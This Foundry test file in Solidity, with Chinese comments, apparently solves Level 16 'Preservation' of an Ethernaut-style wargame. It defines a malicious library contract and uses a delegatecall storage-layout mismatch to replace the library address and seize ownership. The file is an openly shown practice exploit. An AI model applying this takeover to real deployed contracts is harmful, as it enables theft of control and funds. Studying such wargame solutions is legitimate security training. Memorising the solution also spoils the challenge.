// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {PreservationFactory} from "../src/levels/PreservationFactory.sol";
import {Preservation} from "../src/levels/Preservation.sol";

// 恶意"库"：存储布局与 Preservation 对齐（前两个槽填充，第三个槽是 owner）
contract PreservationAttacker {
    address public dummy1; // slot 0 填充
    address public dummy2; // slot 1 填充
    address public owner;  // slot 2 ← 目标
    uint256 public storedTime; // slot 3 填充

    function setTime(uint256 _time) public {
        owner = address(uint160(_time)); // 写"我的 slot 2" = Preservation 的 slot 2
    }
}

// Level 16: Preservation
// 库合约布局（slot 0 = storedTime）与 Preservation（slot 0 = timeZone1Library）错位
// setTime 写 slot 0 实际改的是库地址 → 换成恶意合约 → 再写 slot 2 夺 owner
contract Level16_Preservation_Test is Test {
    address public player = makeAddr("player");
    PreservationFactory public factory;
    Preservation public instance;

    function setUp() public {
        factory = new PreservationFactory();
        instance = Preservation(factory.createInstance(player));
        assertTrue(instance.owner() != player, "player should not start as owner");
    }

    function test_Solve() public {
        PreservationAttacker attacker = new PreservationAttacker();

        // ① 把 timeZone1Library 换成攻击合约（写 slot 0）
        vm.prank(player);
        instance.setFirstTime(uint256(uint160(address(attacker))));
        assertEq(instance.timeZone1Library(), address(attacker), "library not replaced");

        // ② 再调 setFirstTime → delegatecall 到攻击合约 → 写 slot 2 = owner
        vm.prank(player);
        instance.setFirstTime(uint256(uint160(player)));

        assertEq(instance.owner(), player, "ownership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 16 not cleared"
        );
    }
}
